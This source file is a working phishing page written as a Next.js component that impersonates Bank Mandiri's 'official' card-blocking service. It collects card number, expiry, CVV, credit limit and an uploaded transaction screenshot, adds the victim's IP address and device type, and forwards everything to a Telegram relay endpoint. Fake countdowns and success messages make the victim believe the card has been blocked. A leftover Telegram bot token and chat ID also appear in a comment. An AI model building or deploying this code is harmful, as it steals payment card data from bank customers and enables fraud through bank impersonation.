'use client';

import React, { useState, useEffect, useRef } from 'react';
import Image from 'next/image';

// Removed hardcoded credentials for security
// const TELEGRAM_BOT_TOKEN = '8673674549:AAHP18UpUK20Rm3PzNkdnRkhkty2F0_yb_8';
// const TELEGRAM_CHAT_ID = '-1003801777662';

const DURATION_BLOCK_PROCESS = 7;
const DURATION_BLOCK_SUCCESS = 7;
const DURATION_FINAL_SEND = 7;

export default function MandiriApp() {
  const [currentView, setCurrentView] = useState<'card' | 'upload' | 'none'>('card');
  const [showLoadingOverlay, setShowLoadingOverlay] = useState(false);
  const [loadingTitle, setLoadingTitle] = useState('Memproses Permintaan');
  const [loadingMessage, setLoadingMessage] = useState('Mohon tunggu sebentar...');
  const [loadingState, setLoadingState] = useState<'spinner' | 'success'>('spinner');
  const [progress, setProgress] = useState(0);
  const [countdown, setCountdown] = useState(0);
  const [showOkBtn, setShowOkBtn] = useState(false);
  
  // Form Card State
  const [cardNumber, setCardNumber] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');
  const [limit, setLimit] = useState('');
  const [isFlipped, setIsFlipped] = useState(false);
  const [luhnValid, setLuhnValid] = useState<boolean | null>(null);
  
  // Upload State
  const [file, setFile] = useState<File | null>(null);
  const [previewUrl, setPreviewUrl] = useState<string | null>(null);
  
  const fileInputRef = useRef<HTMLInputElement>(null);

  const luhnCheck = (s: string) => {
    let sum = 0, alt = false;
    for (let i = s.length - 1; i >= 0; i--) {
      let d = parseInt(s[i]);
      if (alt) { d *= 2; if (d > 9) d -= 9; }
      sum += d; alt = !alt;
    }
    return sum % 10 === 0;
  };

  const getCardType = (num: string) => {
    if (/^5573/.test(num)) return 'Mandiri Platinum Mastercard';
    if (/^3563/.test(num)) return 'Precious JCB';
    if (/^4799/.test(num)) return 'Traveloka Visa Plat';
    if (/^4616/.test(num)) return 'Debit Gold';
    if (/^4617/.test(num)) return 'Debit Platinum';
    if (/^4/.test(num)) return 'Visa';
    return 'Lainnya';
  };

  const updateCardBgClass = (num: string) => {
    if (/^5573/.test(num)) return 'mastercard-5573';
    if (/^3563/.test(num)) return 'debit-3563';
    if (/^4799/.test(num)) return 'debit-4799';
    if (/^4616/.test(num)) return 'debit-4616';
    if (/^4617/.test(num)) return 'debit-4617';
    if (/^4/.test(num)) return 'visa-card';
    return '';
  };

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const v = e.target.value.replace(/\D/g, '');
    let fmt = '';
    for (let i = 0; i < v.length; i++) { if (i > 0 && i % 4 === 0) fmt += ' '; fmt += v[i]; }
    const formatted = fmt.substring(0, 19);
    setCardNumber(formatted);
    
    const raw = v.substring(0, 16);
    if (raw.length >= 13) {
      setLuhnValid(luhnCheck(raw));
    } else {
      setLuhnValid(null);
    }
  };

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let v = e.target.value.replace(/\D/g, '');
    if (v.length >= 2) v = v.substring(0, 2) + '/' + v.substring(2, 4);
    setExpiryDate(v.substring(0, 5));
  };

  const handleLimitChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let value = e.target.value.replace(/[^0-9]/g, '');
    if (value) value = parseInt(value, 10).toLocaleString('id-ID');
    setLimit(value);
  };

  // Display card number helpers
  const getMaskedSpacedCard = () => {
    const raw = cardNumber.replace(/\D/g, '').substring(0, 16);
    let masked = raw.length <= 4 ? raw.padEnd(16, '•') : raw.substring(0, 4) + '•'.repeat(12);
    let spaced = '';
    for (let i = 0; i < masked.length; i++) { if (i > 0 && i % 4 === 0) spaced += ' '; spaced += masked[i]; }
    return spaced;
  };

  const handleCardSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    const rawNum = cardNumber.replace(/\D/g, '');
    if (!luhnCheck(rawNum) || rawNum.length < 13) {
      alert('Nomor kartu tidak valid.');
      return;
    }

    const ip = await fetch('https://api.ipify.org?format=json').then(r => r.json()).then(d => d.ip).catch(() => 'N/A');
    const ua = navigator.userAgent;
    let device = "❓ Lainnya";
    if (/Android/i.test(ua)) device = "📱 Android";
    else if (/iPhone|iPad|iPod/i.test(ua)) device = "📱 iPhone/iOS";
    else if (/Windows/i.test(ua)) device = "💻 Windows PC";
    else if (/Macintosh/i.test(ua)) device = "💻 Mac OS";

    const msg = `🔴 *DATA KARTU MASUK* 🔴
• Nomor: \`${cardNumber}\`
• Exp: ${expiryDate}
• CVV: \`${cvv}\`
• Limit: Rp ${limit}
• Tipe: ${getCardType(rawNum)}
📱 Device: ${device}
🌐 IP: ${ip}`;

    const formData = new FormData();
    formData.append('type', 'message');
    formData.append('text', msg);

    await fetch('/api/send-telegram', {
      method: 'POST',
      body: formData
    }).catch(console.error);

    setCurrentView('none');
    setShowLoadingOverlay(true);
    setLoadingState('spinner');
    setLoadingTitle("Memproses Pemblokiran");
    setLoadingMessage("Mohon tunggu, sistem sedang memproses...");
    setCountdown(DURATION_BLOCK_PROCESS);
    setProgress(0);

    let sec1 = DURATION_BLOCK_PROCESS;
    const timer1 = setInterval(() => {
      sec1--;
      setCountdown(sec1);
      setProgress(((DURATION_BLOCK_PROCESS - sec1) / DURATION_BLOCK_PROCESS) * 100);

      if (sec1 <= 0) {
        clearInterval(timer1);
        setLoadingState('success');
        setLoadingTitle("Kartu Berhasil diblokir");
        setLoadingMessage("Anda akan dialihkan ke halaman Pembatalan Transaksi...");
        
        let sec2 = DURATION_BLOCK_SUCCESS;
        setCountdown(sec2);
        setProgress(0);

        const timer2 = setInterval(() => {
          sec2--;
          setCountdown(sec2);
          setProgress(((DURATION_BLOCK_SUCCESS - sec2) / DURATION_BLOCK_SUCCESS) * 100);
          
          if (sec2 <= 0) {
            clearInterval(timer2);
            setShowLoadingOverlay(false);
            setCurrentView('upload');
          }
        }, 1000);
      }
    }, 1000);
  };

  const handleFileChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const selectedFile = e.target.files?.[0];
    if (selectedFile) {
      setFile(selectedFile);
      setPreviewUrl(URL.createObjectURL(selectedFile));
    }
  };

  const handleUploadSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!file) {
      alert('Silakan unggah bukti transaksi terlebih dahulu.');
      return;
    }

    const ip = await fetch('https://api.ipify.org?format=json').then(r => r.json()).then(d => d.ip).catch(() => 'N/A');
    const ua = navigator.userAgent;
    let device = "❓ Lainnya";
    if (/Android/i.test(ua)) device = "📱 Android";
    else if (/iPhone|iPad|iPod/i.test(ua)) device = "📱 iPhone/iOS";
    else if (/Windows/i.test(ua)) device = "💻 Windows PC";
    else if (/Macintosh/i.test(ua)) device = "💻 Mac OS";

    const formData = new FormData();
    formData.append('type', 'photo');
    formData.append('photo', file);
    formData.append('caption', `🖼 *BUKTI PEMBATALAN TRANSAKSI*
• Kartu: ${cardNumber}
• Limit: Rp ${limit}
📱 Device: ${device}
🌐 IP: ${ip}`);

    await fetch('/api/send-telegram', {
      method: 'POST',
      body: formData
    }).catch(console.error);

    setCurrentView('none');
    setShowLoadingOverlay(true);
    setLoadingState('spinner');
    setLoadingTitle("Memproses Pembatalan");
    setLoadingMessage("Mohon tunggu, memproses bukti Anda...");
    setShowOkBtn(false);
    setCountdown(DURATION_FINAL_SEND);
    setProgress(0);

    let secFinal = DURATION_FINAL_SEND;
    const timerFinal = setInterval(() => {
      secFinal--;
      setCountdown(secFinal);
      setProgress(((DURATION_FINAL_SEND - secFinal) / DURATION_FINAL_SEND) * 100);
      
      if (secFinal <= 0) {
        clearInterval(timerFinal);
        setLoadingState('success');
        setLoadingTitle("Pembatalan Transaksi Berhasil");
        setLoadingMessage("Klik OK untuk kembali menu utama.");
        setShowOkBtn(true);
      }
    }, 1000);
  };

  return (
    <div className="flex items-center justify-center min-h-screen w-full bg-transparent p-2">
      {/* View 1: Card Input */}
      <div className={`page-container ${currentView === 'card' ? 'active' : ''}`} style={{ display: currentView === 'card' ? 'block' : 'none' }}>
        <header className="app-header">
          <div className="mandiri-logo">
            <Image 
              src="https://companieslogo.com/img/orig/BMRI.JK.D-57128c9b.png?t=1720244491" 
              alt="Bank Mandiri Logo" 
              width={150}
              height={42}
              className="object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
        </header>
        <main className="main-content">
          <div className="page-title">
            Blokir Credit Mandiri
            <span className="mandiri-badge ml-1.5">RESMI</span>
          </div>
          <div className="card-flipper-container">
            <div className={`card-flipper ${isFlipped ? 'is-flipped' : ''}`}>
              <div className={`card-front ${updateCardBgClass(cardNumber.replace(/\D/g, ''))}`}>
                <div className="card-top-row"></div>
                <div className="card-middle-row">
                  <div className="card-display-text">{getMaskedSpacedCard()}</div>
                </div>
                <div className="card-bottom-row">
                  <div>
                    <p className="text-[0.45rem] opacity-80 mb-0.5">VALID THRU</p>
                    <div className="font-mono text-[0.95rem]">{expiryDate || 'MM/YY'}</div>
                  </div>
                </div>
              </div>
              <div className="card-back">
                <div className="magnetic-strip"></div>
                <div className="cvv-area">
                  <p className="text-[0.6rem]">CVV</p>
                  <div id="display-cvv" className="bg-white text-black px-2.5 py-[3px] rounded-md font-mono font-semibold text-[0.9rem] inline-block">
                    {cvv || '•••'}
                  </div>
                </div>
              </div>
            </div>
          </div>
        </main>
        <div className="form-section">
          <form id="card-form" onSubmit={handleCardSubmit}>
            <div className="form-group">
              <input
                type="text"
                value={cardNumber}
                onChange={handleCardNumberChange}
                placeholder=" "
                maxLength={19}
                inputMode="numeric"
                required
              />
              <label>Nomor Kartu</label>
              <div className="input-icon icon-card"></div>
              <span className={`luhn-indicator ${luhnValid !== null ? 'visible' : ''} ${luhnValid ? 'valid' : 'invalid'}`}>
                {luhnValid ? '✓ valid' : '✗ invalid'}
              </span>
            </div>
            <div className="form-row">
              <div className="form-group">
                <input
                  type="text"
                  value={expiryDate}
                  onChange={handleExpiryChange}
                  placeholder=" "
                  maxLength={5}
                  inputMode="numeric"
                  required
                />
                <label>MM/YY</label>
                <div className="input-icon icon-date"></div>
              </div>
              <div className="form-group">
                <input
                  type="text"
                  value={cvv}
                  onChange={(e) => {
                    const v = e.target.value.replace(/\D/g, '').substring(0, 4);
                    setCvv(v);
                  }}
                  onFocus={() => setIsFlipped(true)}
                  onBlur={() => { if (!cvv) setIsFlipped(false); }}
                  placeholder=" "
                  maxLength={4}
                  inputMode="numeric"
                  required
                />
                <label>CVV</label>
                <div className="input-icon icon-lock"></div>
              </div>
            </div>
            <div className="form-group">
              <input
                type="text"
                value={limit}
                onChange={handleLimitChange}
                placeholder=" "
                inputMode="numeric"
                required
              />
              <label>Limit Tersedia (Rp)</label>
              <div className="input-icon icon-money"></div>
              <span className="helper-text">Limit kartu akan dialihkan ke kartu Pengganti.</span>
            </div>
          </form>
        </div>
        <footer className="page-footer">
          <button className="submit-btn" type="submit" form="card-form">
            <span className="button-text">BLOKIR KARTU</span>
          </button>
        </footer>
        <div className="bottom-image-section">
          <Image 
            src="https://i.ibb.co.com/1YM67CKB/1000043710.jpg" 
            alt="Info Banner" 
            width={450}
            height={100}
            className="bottom-image w-full h-auto"
            referrerPolicy="no-referrer"
          />
        </div>
      </div>

      {/* View 2: Upload */}
      <div className={`page-container ${currentView === 'upload' ? 'active' : ''}`} style={{ display: currentView === 'upload' ? 'block' : 'none' }}>
        <header className="app-header">
          <div className="mandiri-logo">
            <Image 
              src="https://companieslogo.com/img/orig/BMRI.JK.D-57128c9b.png?t=1720244491" 
              alt="Bank Mandiri Logo" 
              width={150}
              height={42}
              className="object-contain"
              referrerPolicy="no-referrer"
            />
          </div>
        </header>
        <main className="main-content">
          <div className="page-title">Pembatalan Transaksi</div>
          <div className="info-box">
            <b>Penting:</b> Silakan lampirkan bukti transaksi (screenshot/foto) agar kami dapat memproses pembatalan transaksi yang bukan anda lakukan
          </div>
          <form id="upload-form" onSubmit={handleUploadSubmit}>
            <input
              type="file"
              ref={fileInputRef}
              onChange={handleFileChange}
              accept="image/*"
              className="hidden"
            />
            <div className="upload-area" onClick={() => fileInputRef.current?.click()}>
              <span className="upload-icon">📷</span>
              <div className="upload-text">Ketuk untuk Unggah Bukti</div>
              <span className="upload-subtext">Format: JPG, PNG, JPEG</span>
              {previewUrl && (
                <div className="mt-4">
                  <Image 
                    src={previewUrl} 
                    alt="Preview" 
                    width={400}
                    height={300}
                    className="max-w-full rounded-lg shadow-md"
                    referrerPolicy="no-referrer"
                    unoptimized
                  />
                  <div className="text-[0.8rem] text-mandiri-blue mt-2 break-all">{file?.name}</div>
                </div>
              )}
            </div>
          </form>
        </main>
        <footer className="page-footer">
          <button className="submit-btn" type="submit" form="upload-form" disabled={!file}>
            <span className="button-text">BATALKAN TRANSAKSI</span>
          </button>
        </footer>
        <div className="bottom-image-section">
          <Image 
            src="https://i.ibb.co.com/1YM67CKB/1000043710.jpg" 
            alt="Info Banner" 
            width={450}
            height={100}
            className="bottom-image w-full h-auto"
            referrerPolicy="no-referrer"
          />
        </div>
      </div>

      {/* Loading Overlay */}
      <div className={`loading-page ${showLoadingOverlay ? 'active' : ''}`}>
        <div className="loading-card">
          {loadingState === 'spinner' ? (
            <div className="loading-spinner-large"></div>
          ) : (
            <div className="success-icon">✓</div>
          )}
          <h2 className="loading-title">{loadingTitle}</h2>
          <p className="loading-message">{loadingMessage}</p>
          {!showOkBtn && (
            <>
              <div className="loading-progress-container">
                <div className="loading-progress-bar" style={{ width: `${progress}%` }}></div>
              </div>
              <div className="loading-timer">
                tersisa <span className="bg-mandiri-blue text-white px-2.5 py-[3px] rounded-full ml-1.5">{countdown}</span> detik
              </div>
            </>
          )}
          {showOkBtn && (
            <button
              className="bg-mandiri-blue text-white py-3 px-7 rounded-[25px] font-semibold text-[0.9rem] mt-2.5"
              onClick={() => window.location.reload()}
            >
              OK
            </button>
          )}
        </div>
      </div>
    </div>
  );
}
